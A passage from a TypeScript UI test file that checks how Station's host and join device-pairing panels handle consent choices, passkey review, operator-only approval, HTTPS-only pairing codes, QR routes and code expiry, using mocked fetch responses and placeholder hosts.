        name: /someone@example\.test’s device/,
      });
      expect(
        screen.queryByRole('radio', {
          name: /Collaborator Account’s device/,
        }),
      ).toBeNull();
      const hint = screen.getByText(
        'To use Collaborator Account’s account instead, ask them to open the invitation without Tailscale.',
      );
      const personal = screen.getByRole('radio', {
        name: /This is my device/,
      });
      expect(personal.compareDocumentPosition(hint)).toBe(
        Node.DOCUMENT_POSITION_FOLLOWING,
      );
      fireEvent.click(person);
      expect((person as HTMLInputElement).checked).toBe(true);
      fireEvent.click(personal);
      expect((personal as HTMLInputElement).checked).toBe(true);
      expect((person as HTMLInputElement).checked).toBe(false);
    });

    test('a passkey owner reviews rights and answers a verified login beside an account in the app', async () => {
      preview({
        ...tailnetRequest(),
        numberEntry: 'passkey-page',
        scope: 'orchestration:read',
        accountCandidate: {
          issuer: 'https://accounts.example.test',
          subject: 'account-123',
          displayName: 'Guest',
        },
      });
      const personal = await screen.findByRole('radio', {
        name: /This is my device/,
      });
      expect(
        screen.queryByRole('radio', {
          name: /someone@example\.test’s device/,
        }),
      ).toBeNull();
      expect(
        screen.queryByRole('radio', { name: /Guest’s device/ }),
      ).toBeNull();
      expect(
        screen.getByText(
          'To use Guest’s account instead, ask them to open the invitation without Tailscale.',
        ),
      ).toBeTruthy();
      expect(
        screen.getByText(
          'Approve this request in the Station app on Station’s computer.',
        ),
      ).toBeTruthy();
      const next = screen.getByRole<HTMLButtonElement>('button', {
        name: 'Continue',
      });
      expect(next.disabled).toBe(true);
      fireEvent.click(personal);
      expect(next.disabled).toBe(false);
    });

    test('asking for access while signed in leaves both device choices open', async () => {
      preview({
        requestId: 'owner-request',
        offerId: 'owner-offer',
        deviceName: 'New browser',
        source: 'same-origin',
        status: 'pending',
        expiresAt: Date.now() + 60_000,
        accountCandidate: {
          issuer: 'https://accounts.example.test',
          subject: 'guest-123',
          displayName: 'Guest',
        },
      });
      const group = within(
        await screen.findByRole('group', { name: 'Whose device is this?' }),
      );
      for (const name of [/Guest’s device/, /This is my device/])
        expect(
          group.getByRole<HTMLInputElement>('radio', { name }).checked,
        ).toBe(false);
      expect(
        screen.getByRole<HTMLButtonElement>('button', { name: 'Approve' })
          .disabled,
      ).toBe(true);
    });

    test('the operator’s own login asks nothing new', async () => {
      const replies = pairingReplies(
        'owner@example.test',
        'Owner phone',
        'operator',
      );
      const { confirmBody } = renderWith(
        replies.list,
        replies.confirmed(false),
      );
      await screen.findByText('Asking as owner@example.test');
      expect(screen.queryByText(ownerNotice)).toBeNull();
      expect(
        screen.queryByRole('checkbox', { name: /Recognize this device/ }),
      ).toBeNull();
      expect(
        screen.queryByRole('group', { name: 'Whose device is this?' }),
      ).toBeNull();
      enterMatchNumber();
      fireEvent.click(screen.getByRole('button', { name: 'Approve' }));
      expect(await confirmBody()).toBe(
        JSON.stringify({ matchNumber: MATCH_NUMBER }),
      );
    });

    test('a second device under somebody else’s login belongs to that person', async () => {
      const replies = pairingReplies(
        'guest@example.test',
        'Tablet 2',
        'person',
      );
      const { confirmBody } = renderWith(replies.list, replies.confirmed(true));
      expect(
        await screen.findByText(
          'This device will belong to guest@example.test.',
        ),
      ).toBeTruthy();
      expect(
        screen.queryByRole('group', { name: 'Whose device is this?' }),
      ).toBeNull();
      enterMatchNumber();
      fireEvent.click(screen.getByRole('button', { name: 'Approve' }));
      expect(await confirmBody()).toBe(
        JSON.stringify({
          bindVerifiedIdentity: true,
          matchNumber: MATCH_NUMBER,
        }),
      );
    });

    test('a request only the operator can approve has Approve disabled', async () => {
      preview({
        ...tailnetRequest('operator-required'),
        source: 'pairing-code',
        requester: undefined,
      });
      expect(
        await screen.findByText(
          'Only this Station’s operator can approve this device.',
        ),
      ).toBeTruthy();
      expect(
        (screen.getByRole('button', { name: 'Approve' }) as HTMLButtonElement)
          .disabled,
      ).toBe(true);
    });
  });

  test('names number fields and Approve buttons by device when several requests are listed', async () => {
    const target = {
      requestId: 'phone-request',
      offerId: 'phone-offer',
      deviceName: 'Phone',
      status: 'pending',
      scope: 'orchestration:read',
      expiresAt: Date.now() + 60_000,
    };
    const other = {
      ...target,
      requestId: 'laptop-request',
      offerId: 'laptop-offer',
      deviceName: 'Laptop',
    };
    const request = vi.fn<typeof fetch>(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({ requests: [target, other] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (path === '/api/pairing/requests/laptop-request/confirm')
        return response({ ...other, status: 'confirmed' });
      return response({ error: 'unexpected' }, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => 'operator-credential'}
        request={request}
        onCancel={vi.fn()}
      />,
    );
    const laptop = await screen.findByRole('textbox', {
      name: 'Number shown on the device for Laptop',
    });
    const phone = screen.getByRole('textbox', {
      name: 'Number shown on the device for Phone',
    });
    for (const input of [laptop, phone]) {
      expect((input as HTMLInputElement).labels?.[0]?.textContent).toBe(
        'Number shown on the device',
      );
    }
    fireEvent.change(laptop, { target: { value: MATCH_NUMBER } });
    expect((phone as HTMLInputElement).value).toBe('');
    expect(
      screen.getByRole('button', { name: 'Approve Phone' }).textContent,
    ).toBe('Approve');
    const approveLaptop = screen.getByRole('button', {
      name: 'Approve Laptop',
    });
    expect(approveLaptop.textContent).toBe('Approve');
    fireEvent.click(approveLaptop);
    await waitFor(() =>
      expect(
        request.mock.calls
          .filter(([, init]) => init?.method === 'POST')
          .map(([url, init]) => [new URL(String(url)).pathname, init?.body]),
      ).toEqual([
        [
          '/api/pairing/requests/laptop-request/confirm',
          JSON.stringify({ matchNumber: MATCH_NUMBER }),
        ],
      ]),
    );
  });

  test('focused account review offers only the requested browser and posts its exact request', async () => {
    const base = 'https://station.example.test';
    const target = {
      requestId: 'selected',
      offerId: 'selected-offer',
      deviceName: 'Selected browser',
      status: 'pending',
      source: 'same-origin',
      scope: 'orchestration:read',
      requireAccountBinding: true,
      numberEntry: 'passkey-page',
      accountCandidate: {
        issuer: 'https://accounts.example.test',
        subject: 'account-123',
        displayName: 'Fixture account',
      },
      expiresAt: Date.now() + 60_000,
    };
    const other = {
      ...target,
      requestId: 'other',
      offerId: 'other-offer',
      deviceName: 'Another browser',
    };
    vi.spyOn(window, 'open').mockReturnValue(null);
    const reviewPath = '/api/pairing/requests/selected/account-consent';
    const request = vi.fn<typeof fetch>(async (input) => {
      switch (new URL(String(input)).pathname) {
        case '/api/pairing/requests':
          return response({ requests: [other, target] });
        case '/api/pairing/devices':
          return response({ devices: [] });
        case reviewPath:
          return response(
            {
              status: 'step_up_required',
              transaction: {
                id: 'review',
                reviewUrl: 'https://station.example.test:8443/consent/review',
                expiresAt: Date.now() + 60_000,
              },
            },
            202,
          );
        default:
          return response({ error: 'unexpected' }, 500);
      }
    });
    render(
      <HostDevicePairingPanel
        apiBase={base}
        publicEndpoint={base}
        getCredential={() => undefined}
        request={request}
        onCancel={vi.fn()}
        focusRequestId={target.requestId}
      />,
    );
    await screen.findByText(target.deviceName, { exact: true });
    expect(screen.queryByText(other.deviceName, { exact: true })).toBeNull();
    expect(
      screen.queryByRole('button', { name: 'Create pairing code' }),
    ).toBeNull();
    fireEvent.click(
      screen.getByRole('radio', {
        name: /Fixture account’s device/,
      }),
    );
    fireEvent.click(screen.getByRole('button', { name: 'Continue' }));
    await screen.findByRole('link', { name: 'Review access change' });
    const decisions = request.mock.calls.filter(
      ([, init]) => init?.method === 'POST',
    );
    expect(decisions).toHaveLength(1);
    expect(new URL(String(decisions[0]?.[0])).pathname).toBe(reviewPath);
  });

  test('account binding opens the passkey consent review after an explicit choice', async () => {
    const request = {
      requestId: 'account-request',
      offerId: 'account-offer',
      deviceName: 'Collaborator phone',
      status: 'pending',
      source: 'pairing-code',
      accountCandidate: {
        issuer: 'https://accounts.example.test',
        subject: 'account-123',
        displayName: 'Collaborator Account',
      },
      expiresAt: Date.now() + 60_000,
    };
    let requested = false;
    vi.spyOn(window, 'open').mockReturnValue(null);
    const fetchSpy = vi
      .spyOn(globalThis, 'fetch')
      .mockImplementation(async (input) => {
        const path = new URL(String(input)).pathname;
        if (path === '/api/pairing/requests')
          return response({ requests: [request] });
        if (path === '/api/pairing/devices') return response({ devices: [] });
        if (path === '/api/pairing/requests/account-request/account-consent') {
          requested = true;
          return response(
            {
              status: 'step_up_required',
              transaction: {
                id: 'txn-1',
                reviewUrl: 'https://station.example.test:8443/consent/txn-1',
                expiresAt: Date.now() + 60000,
              },
            },
            202,
          );
        }
        return response({ error: 'unexpected' }, 500);
      });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    const account = await screen.findByRole('radio', {
      name: /Collaborator Account’s device/,
    });
    expect(
      screen.queryByText(/open the invitation without Tailscale/),
    ).toBeNull();
    expect((account as HTMLInputElement).checked).toBe(false);
    const approve = screen.getByRole('button', { name: 'Approve' });
    expect((approve as HTMLButtonElement).disabled).toBe(true);
    fireEvent.click(account);
    expect((account as HTMLInputElement).checked).toBe(true);
    fireEvent.click(screen.getByText('Account details'));
    expect(
      screen.getByText(/Account provider: https:\/\/accounts\.example\.test/),
    ).toBeTruthy();
    expect(screen.getByText(/Account ID: account-123/)).toBeTruthy();
    const proceed = screen.getByRole('button', { name: 'Continue' });
    expect((proceed as HTMLButtonElement).disabled).toBe(false);
    expect(
      screen.queryByRole('textbox', { name: /Number shown on/ }),
    ).toBeNull();
    fireEvent.click(proceed);
    await waitFor(() => expect(requested).toBe(true));
    const call = fetchSpy.mock.calls.find(([input]) =>
      new URL(String(input)).pathname.endsWith(
        '/account-request/account-consent',
      ),
    );
    expect(call![1]?.body).toBe('{}');
    expect(
      await screen.findByRole('link', { name: 'Review access change' }),
    ).toHaveProperty('href', 'https://station.example.test:8443/consent/txn-1');
  });

  test('an account candidate requires explicit Personal Device approval when it is not bound', async () => {
    const request = {
      requestId: 'personal-account-request',
      deviceName: 'Personal tablet',
      status: 'pending',
      source: 'pairing-code',
      accountCandidate: {
        issuer: 'https://accounts.example.test',
        subject: 'account-123',
        displayName: 'Collaborator Account',
      },
      expiresAt: Date.now() + 60_000,
    };
    let body: BodyInit | null | undefined;
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({ requests: [request] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (path.endsWith('/confirm')) {
        body = init?.body;
        return response({ ...request, status: 'confirmed' });
      }
      return response({ error: 'unexpected' }, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    const approve = await screen.findByRole('button', { name: 'Approve' });
    expect((approve as HTMLButtonElement).disabled).toBe(true);
    const group = screen.getByRole('group', { name: 'Whose device is this?' });
    const account = within(group).getByRole('radio', {
      name: 'Collaborator Account’s device They use Station as themselves, in the Projects they’re added to. At first they can only read shared work. Station may ask for your passkey.',
    });
    const own = within(group).getByRole('radio', {
      name: "This is my device Once Collaborator Account signs out there, it acts as you, the Station owner, with the access you approve here. That can include running commands on Station's computer.",
    });
    expect((account as HTMLInputElement).checked).toBe(false);
    expect((own as HTMLInputElement).checked).toBe(false);
    const details = within(group)
      .getByText('Account details')
      .closest('details');
    expect(details?.open).toBe(false);
    expect(details?.textContent).toContain(request.accountCandidate.issuer);
    expect(details?.textContent).toContain(request.accountCandidate.subject);
    fireEvent.click(own);
    expect((approve as HTMLButtonElement).disabled).toBe(false);
    enterMatchNumber();
    fireEvent.click(approve);
    await waitFor(() =>
      expect(body).toBe(JSON.stringify({ matchNumber: MATCH_NUMBER })),
    );
  });

  test('account-binding refusal does not retry as ordinary device approval', async () => {
    const request = {
      requestId: 'stale-account-request',
      deviceName: 'Stale account phone',
      status: 'pending',
      source: 'pairing-code',
      accountCandidate: {
        issuer: 'https://accounts.example.test',
        subject: 'stale-account',
        displayName: 'Stale Account',
      },
      expiresAt: Date.now() + 60_000,
    };
    let confirms = 0;
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({ requests: [request] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (path.endsWith('/account-consent')) {
        confirms += 1;
        return response({ error: 'person_binding_unavailable' }, 409);
      }
      return response({ error: 'unexpected' }, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => 'operator-credential'}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(
      await screen.findByRole('radio', {
        name: /Stale Account’s device/,
      }),
    );
    fireEvent.click(screen.getByRole('button', { name: 'Continue' }));
    expect(
      await screen.findByText(/Identity binding is no longer available/),
    ).toBeTruthy();
    expect(confirms).toBe(1);
  });

  test('missing operator session offers passkey enrollment and sign-in', async () => {
    const pending = {
      requestId: 'member',
      deviceName: 'Member browser',
      status: 'pending',
      source: 'pairing-code',
      requireAccountBinding: true,
      accountCandidate: {
        issuer: 'urn:station:test',
        subject: 'member',
        displayName: 'Member',
      },
      expiresAt: Date.now() + 60_000,
    };
    vi.spyOn(window, 'open').mockReturnValue(null);
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({ requests: [pending] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (path.endsWith('/account-consent'))
        return response(
          {
            error: { code: 'operator_session_required' },
            signInUrl: 'https://station.example.test:8443/operator/sign-in',
          },
          403,
        );
      return response({}, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => undefined}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(
      await screen.findByRole('radio', { name: /Member’s device/ }),
    );
    expect(screen.queryByText('Change')).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: 'Continue' }));
    expect(await screen.findByText(/needs an owner passkey/)).toBeTruthy();
    expect(
      screen.getByRole('link', { name: 'enroll an owner passkey' }),
    ).toHaveProperty(
      'href',
      'https://station.example.test:8443/operator/passkeys/enroll',
    );
    expect(
      screen.getByRole('link', { name: 'Sign in as operator' }),
    ).toBeTruthy();
  });

  test('without a trusted consent origin the guidance names configuration and host CLI', async () => {
    const pending = {
      requestId: 'member-no-origin',
      deviceName: 'Member browser',
      status: 'pending',
      source: 'pairing-code',
      requireAccountBinding: true,
      accountCandidate: {
        issuer: 'urn:station:test',
        subject: 'member',
        displayName: 'Member',
      },
      expiresAt: Date.now() + 60_000,
    };
    vi.spyOn(window, 'open').mockReturnValue(null);
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const path = new URL(String(input)).pathname;
      if (path === '/api/pairing/requests')
        return response({ requests: [pending] });
      if (path === '/api/pairing/devices') return response({ devices: [] });
      if (path.endsWith('/account-consent'))
        return response(
          { error: { code: 'operator_session_required' }, signInUrl: null },
          403,
        );
      return response({}, 500);
    });
    render(
      <HostDevicePairingPanel
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => undefined}
        onCancel={vi.fn()}
      />,
    );
    fireEvent.click(
      await screen.findByRole('radio', { name: /Member’s device/ }),
    );
    fireEvent.click(screen.getByRole('button', { name: 'Continue' }));
    expect(
      await screen.findByText('STATION_TRUSTED_CONSENT_ORIGIN'),
    ).toBeTruthy();
    expect(
      screen.getByText(
        'station environment access approve member-no-origin --bind-account',
      ),
    ).toBeTruthy();
    expect(screen.getByRole('link', { name: 'Passkey setup' })).toBeTruthy();
    expect(
      screen.queryByRole('link', { name: 'enroll an owner passkey' }),
    ).toBeNull();
  });
});

test('refuses an HTTP LAN pairing code before posting an offer and preserves explicit HTTPS entry', async () => {
  const request = vi.fn(
    async (_input: RequestInfo | URL, init?: RequestInit) =>
      init?.method === 'POST'
        ? response({ error: 'unavailable' }, 503)
        : response({ requests: [], devices: [] }),
  );
  render(
    <HostDevicePairingPanel
      apiBase="http://192.168.1.2:19441"
      publicEndpoint="http://192.168.1.2:19441"
      getCredential={() => undefined}
      request={request}
      onCancel={vi.fn()}
    />,
  );
  fireEvent.click(screen.getByRole('button', { name: 'Create pairing code' }));
  expect((await screen.findByRole('alert')).textContent).toContain('HTTPS');
  expect(
    request.mock.calls.filter(([, init]) => init?.method === 'POST'),
  ).toHaveLength(0);
  fireEvent.change(screen.getByLabelText('Pairing endpoint'), {
    target: { value: 'https://computer.example.test/path' },
  });
  fireEvent.click(screen.getByRole('button', { name: 'Create pairing code' }));
  await waitFor(() =>
    expect(
      request.mock.calls.filter(([, init]) => init?.method === 'POST'),
    ).toHaveLength(1),
  );
  expect(
    JSON.parse(
      String(
        request.mock.calls.find(([, init]) => init?.method === 'POST')?.[1]
          ?.body,
      ),
    ).endpoint,
  ).toBe('https://computer.example.test');
});

describe('Pair phone quick flow (owner-device standing, 2026-11-02)', () => {
  function quickPairRequest(
    routes: unknown = {
      environmentId: 'env-1',
      routes: [
        // Cleartext is never offered for a secret-bearing code.
        { kind: 'lan', url: 'http://192.168.50.16:3774' },
        { kind: 'tailscale-https', url: 'https://kontour.example.ts.net' },
        { kind: 'tailscale-https', url: 'https://kontour.example.ts.net:8443' },
      ],
    },
  ) {
    const requests: unknown[] = [];
    let offers = 0;
    const deleted: string[] = [];
    const created: { endpoint: string; approval: string }[] = [];
    const request = vi.fn(
      async (input: RequestInfo | URL, init?: RequestInit) => {
        const url = new URL(String(input));
        if (url.pathname === '/api/system/routes') return response(routes);
        if (url.pathname === '/api/pairing/requests')
          return response({ requests });
        if (url.pathname === '/api/pairing/devices')
          return response({ devices: [] });
        if (url.pathname === '/api/pairing/offers' && init?.method === 'POST') {
          const body = JSON.parse(String(init.body)) as {
            endpoint: string;
            scope: string;
            approval: string;
          };
          created.push({ endpoint: body.endpoint, approval: body.approval });
          offers += 1;
          return response(
            {
              protocolVersion: 1,
              environmentId: 'env-1',
              offerId: `offer-${offers}`,
              challenge: 'challenge',
              manualCode: `CODE${offers}`,
              endpoint: body.endpoint,
              scope: body.scope,
              expiresAt: Date.now() + 5 * 60_000,
            },
            201,
          );
        }
        if (
          url.pathname.startsWith('/api/pairing/offers/') &&
          init?.method === 'DELETE'
        ) {
          deleted.push(decodeURIComponent(url.pathname.split('/').pop()!));
          return new Response(null, { status: 204 });
        }
        return response({ error: 'unexpected' }, 404);
      },
    );
    return { request, created, deleted, requests };
  }

  test.each([
    {
      status: 'pending',
      gate: 'number',
      message: 'Check the number on New phone',
    },
    {
      status: 'pending',
      gate: 'passkey',
      message: 'Check the number on the passkey page',
    },
    {
      status: 'pending',
      gate: 'operator',
      message: 'Only this Station’s operator can approve this device.',
    },
    {
      status: 'confirmed',
      gate: 'finish',
      message: 'Finish connecting on New phone',
    },
  ])(
    'a request for the displayed code preserves the next step ($gate)',
    async ({ status, gate, message }) => {
      const { request, requests } = quickPairRequest();
      requests.push({
        deviceName: 'New phone',
        requestId: 'request-phone',
        offerId: 'offer-1',
        scope: pairingScopePresetString('standard'),
        source: 'pairing-code',
        status,
        ...(gate === 'passkey' && { numberEntry: 'passkey-page' }),
        ...(gate === 'operator' && { deviceOwner: 'operator-required' }),
        createdAt: Date.now(),
        expiresAt: Date.now() + 60000,
      });
      render(
        <HostDevicePairingPanel
          quickPair
          apiBase="https://station.example.test"
          publicEndpoint="https://station.example.test"
          getCredential={() => 'device'}
          request={request}
          onCancel={vi.fn()}
        />,
      );
      const step = await screen.findByText(message);
      if (gate !== 'operator') expect(step.getAttribute('role')).toBe('status');
      expect(screen.queryByText('Approved — waiting for device')).toBeNull();
      expect(screen.queryByText(/Next, type the number/)).toBeNull();
      const number = screen.queryByRole('textbox', { name: /Number shown on/ });
      expect(Boolean(number)).toBe(gate === 'number');
      if (gate === 'operator') {
        expect(
          screen.getByRole<HTMLButtonElement>('button', { name: 'Approve' })
            .disabled,
        ).toBe(true);
      }
      if (gate === 'passkey') {
        expect(screen.getByRole('button', { name: 'Continue' })).toBeTruthy();
        expect(screen.queryByRole('button', { name: 'Approve' })).toBeNull();
      }
      expect(screen.queryByTestId('pairing-qr')).toBeNull();
      expect(screen.queryByText('CODE1')).toBeNull();
      expect(screen.queryByText('New phone is connected')).toBeNull();
      expect(
        request.mock.calls.some(([url]) =>
          /\/(approve|confirm)(?:$|[/?])/.test(String(url)),
        ),
      ).toBe(false);
    },
  );

  test('only a successful refresh can end the displayed review, without claiming the phone connected', async () => {
    vi.useFakeTimers();
    try {
      const { request, requests } = quickPairRequest();
      render(
        <HostDevicePairingPanel
          quickPair
          apiBase="https://station.example.test"
          publicEndpoint="https://station.example.test"
          getCredential={() => 'device'}
          request={request}
          onCancel={vi.fn()}
        />,
      );
      await act(async () => vi.advanceTimersByTimeAsync(0));
      expect(screen.getByText('CODE1')).toBeTruthy();
      requests.push({
        deviceName: 'New phone',
        requestId: 'request-phone',
        offerId: 'offer-1',
        scope: pairingScopePresetString('standard'),
        source: 'pairing-code',
        status: 'confirmed',
        createdAt: Date.now(),
        expiresAt: Date.now() + 60000,
      });
      await act(async () => vi.advanceTimersByTimeAsync(1000));
      expect(screen.getByText('Finish connecting on New phone')).toBeTruthy();
      request.mockResolvedValueOnce(response({}, 401));
      await act(async () => vi.advanceTimersByTimeAsync(1000));
      expect(screen.queryByText(/no longer waiting/)).toBeNull();
      expect(screen.queryByText('CODE1')).toBeNull();
      requests.length = 0;
      await act(async () => {
        fireEvent.click(
          screen.getByRole('button', { name: 'Check connection again' }),
        );
      });
      const ended = screen.getByText(/no longer waiting/);
      expect(ended.getAttribute('role')).toBe('status');
      expect(ended.textContent).toContain('Devices with access');
      expect(screen.queryByText('New phone is connected')).toBeNull();
      expect(screen.queryByText('CODE1')).toBeNull();
    } finally {
      vi.useRealTimers();
    }
  });

  test('a request from another offer leaves this phone’s code in place', async () => {
    const { request, requests } = quickPairRequest();
    requests.push({
      deviceName: 'Other phone',
      requestId: 'other',
      offerId: 'another',
      scope: pairingScopePresetString('standard'),
      source: 'pairing-code',
      status: 'pending',
      createdAt: Date.now(),
      expiresAt: Date.now() + 60000,
    });
    render(
      <HostDevicePairingPanel
        quickPair
        apiBase="https://station.example.test"
        publicEndpoint="https://station.example.test"
        getCredential={() => 'device'}
        request={request}
        onCancel={vi.fn()}
      />,
    );
    expect(await screen.findByText('CODE1')).toBeTruthy();
    expect(await screen.findByText('Other access requests (1)')).toBeTruthy();
    expect(screen.getByTestId('pairing-qr')).toBeTruthy();
    expect(screen.queryByText('Check the number on Other phone')).toBeNull();
  });

  test.each([
    ['stable', 'Station', /^station-stable:\/\/pair\?/],
    ['nightly', 'Station Nightly', /^station-nightly:\/\/pair\?/],
  ] as const)(
    'says under the QR code which app it opens, %s, and Change reaches the choice (#6048)',
    async (channel, appName, link) => {
      const { request } = quickPairRequest();
      render(
        <HostDevicePairingPanel
          quickPair
          apiBase="http://127.0.0.1:3774"
          publicEndpoint="http://127.0.0.1:3774"
          getCredential={() => 'device'}
          request={request}
          onCancel={vi.fn()}
          initialClientChannel={channel}
        />,
      );
      const qr = await screen.findByTestId('pairing-qr');
      // The line names the app the link in the QR code opens.
      expect(qr.getAttribute('data-payload')).toMatch(link);
      const opens = screen.getByTestId('pairing-qr-opens');
      expect(opens.textContent).toBe(
        `Scan it with your phone’s Camera app. Opens ${appName}. Change`,
      );
      const more = screen.getByText('More options').closest('details')!;
      expect(more.open).toBe(false);
      fireEvent.click(
        within(opens).getByRole('button', {
          name: 'Change which app the QR code opens',
        }),
      );
      expect(more.open).toBe(true);
      const select = screen.getByLabelText(
        'Pairing client channel',
      ) as HTMLSelectElement;
      expect(document.activeElement).toBe(select);
      // Choosing the other app changes the line and the link together.
      fireEvent.change(select, {
        target: { value: channel === 'stable' ? 'nightly' : 'stable' },
      });
      expect(screen.getByTestId('pairing-qr-opens').textContent).toContain(
        channel === 'stable' ? 'Opens Station Nightly.' : 'Opens Station.',
      );
    },
  );

  test('opens straight to a pairing code on the best reachable route', async () => {
    const { request, created } = quickPairRequest();
    render(
      <HostDevicePairingPanel
        quickPair
        apiBase="http://127.0.0.1:3774"
        publicEndpoint="http://127.0.0.1:3774"
        getCredential={() => 'device'}
        request={request}
        onCancel={vi.fn()}
      />,
    );
    expect(await screen.findByTestId('pairing-qr')).toBeTruthy();
    // The first HTTPS route opens; cleartext LAN and loopback are not offered.
    expect(created).toEqual([
      { endpoint: 'https://kontour.example.ts.net', approval: 'on-request' },
    ]);
    expect(screen.getByText('CODE1')).toBeTruthy();
    expect(
      (
        screen.getByRole('radio', {
          name: /kontour\.example\.ts\.net$/,
        }) as HTMLInputElement
      ).checked,
    ).toBe(true);
    expect(screen.queryByRole('radio', { name: /127\.0\.0\.1/ })).toBeNull();
    expect(screen.queryByRole('radio', { name: /Local network/ })).toBeNull();
  });

  test('a visible pairing code expires while reconnect pauses protected reads', async () => {
    vi.useFakeTimers();
    try {
      const retry = deferred<boolean>();
      const { request } = quickPairRequest();
      render(
        <HostDevicePairingPanel
          quickPair
          apiBase="http://127.0.0.1:3774"
          publicEndpoint="http://127.0.0.1:3774"
          getCredential={() => 'device'}
          request={request}
          onReconnect={() => retry.promise}
          onCancel={vi.fn()}
        />,
      );
      await act(async () => vi.advanceTimersByTimeAsync(0));
      expect(screen.getByText('CODE1')).toBeTruthy();
      expect(screen.getByRole('button', { name: 'Copy code' })).toBeTruthy();
      fireEvent.click(screen.getByText('More options'));
      fireEvent.change(screen.getByLabelText('Browser app address'), {
        target: { value: 'https://browser.example.test' },
      });
      expect(
        screen.getByRole('button', { name: 'Copy browser link' }),
      ).toBeTruthy();
      request.mockImplementation(async () =>
        response({ error: { code: 'authentication_required' } }, 401),
      );
      await act(async () => vi.advanceTimersByTimeAsync(1_000));
      fireEvent.click(
        screen.getByRole('button', { name: 'Reconnect this Station' }),
      );
      const before = request.mock.calls.length;
      await act(async () => vi.advanceTimersByTimeAsync(5 * 60_000));
      expect(screen.getByText('This code expired.')).toBeTruthy();
      expect(screen.queryByText('CODE1')).toBeNull();
      expect(screen.queryByTestId('pairing-qr')).toBeNull();
      expect(screen.queryByRole('button', { name: /^Copy/ })).toBeNull();
      expect(
        screen.getByRole('radio', { name: /:8443/ }).hasAttribute('disabled'),
      ).toBe(true);
      for (const name of ['New code', 'Reconnecting…']) {
        expect(
          screen.getByRole('button', { name }).hasAttribute('disabled'),
        ).toBe(true);
      }
      expect(request).toHaveBeenCalledTimes(before);
      await act(async () => retry.resolve(false));
      expect(
        screen.getByRole('button', { name: 'Reconnect this Station' }),
      ).toBeTruthy();
      expect(request).toHaveBeenCalledTimes(before);
    } finally {
      vi.useRealTimers();
    }
  });

  test('switching route replaces the code and cancels the old one', async () => {
    const { request, created, deleted } = quickPairRequest();
    render(
      <HostDevicePairingPanel
        quickPair
        apiBase="http://127.0.0.1:3774"
        publicEndpoint="http://127.0.0.1:3774"
        getCredential={() => 'device'}
        request={request}
        onCancel={vi.fn()}
      />,
    );
    await screen.findByText('CODE1');
    fireEvent.click(screen.getByRole('radio', { name: /:8443/ }));
    expect(await screen.findByText('CODE2')).toBeTruthy();
    expect(created).toEqual([
      { endpoint: 'https://kontour.example.ts.net', approval: 'on-request' },
      {
        endpoint: 'https://kontour.example.ts.net:8443',
        approval: 'on-request',
      },
    ]);
    await waitFor(() => expect(deleted).toEqual(['offer-1']));
  });

  test('with no reachable route, it explains and shows the address form', async () => {
    const { request, created } = quickPairRequest({
      environmentId: 'env-1',
      routes: [],
    });
    render(
      <HostDevicePairingPanel
        quickPair
        apiBase="http://127.0.0.1:3774"
        publicEndpoint="http://127.0.0.1:3774"
        getCredential={() => 'device'}
        request={request}
        onCancel={vi.fn()}
      />,
    );
    expect(await screen.findByLabelText('Pairing endpoint')).toBeTruthy();
    expect(created).toEqual([]);
    expect(screen.queryByTestId('pairing-qr')).toBeNull();
  });
});

test('Stop waiting preserves a newer request before polling starts', async () => {
  const endpoint = 'https://station.example.test';
  mockRequesterFetch().mockResolvedValueOnce(
    response(
      {
        environmentId: 'environment-direct',
        offerId: 'offer-direct',
        proof: 'proof-direct',
        requestId: 'request-direct',
        expiresAt: Date.now() + 60_000,
      },
      202,
    ),
  );
  render(
    <JoinDevicePairingPanel
      initialMode="direct"
      directEndpoint={endpoint}
      directLabel="Kontour"
      onApprovalPending={(request) => request}
      onPaired={vi.fn()}
      onCancel={vi.fn()}
    />,
  );
  fireEvent.click(screen.getByRole('button', { name: 'Request access' }));
  const stop = await screen.findByRole('button', { name: 'Stop waiting' });
  const pending = loadPendingExchange(endpoint, 'direct');
  if (!pending) throw new Error('Expected the direct request to be stored');
  const approval = () => observePendingPairingApproval(endpoint, Date.now());
  expect(approval()?.requestId).toBe(pending.requestId);

  savePendingExchange({ ...pending, requestId: 'replacement' });
  fireEvent.click(stop);
  expect(approval()?.requestId).toBe('replacement');
});

test('a pairing code connects, and an approval wait stays in place while the caller owns completion', async () => {
  const now = Date.now();
  const fetchMock = mockRequesterFetch().mockResolvedValueOnce(
    response({
      requestId: 'request-owned',
      offerId: 'offer-owned',
      deviceName: 'Pixel',
      scope: 'station:interactive',
      createdAt: now,
      expiresAt: now + 300_000,
      status: 'pending',
    }),
  );
  const order: string[] = [];
  const onApprovalPending = vi.fn((pending: PendingPairingExchange) => ({
    ...pending,
    targetConnectionId: 'saved-kontour',
    targetConnectionLabel: 'Kontour',
  }));
  const onApprovalCancelled = vi.fn((pending: PendingPairingExchange) => {
    order.push('cancelled');
    // The owner hears first, while the stored request still exists.
    expect(
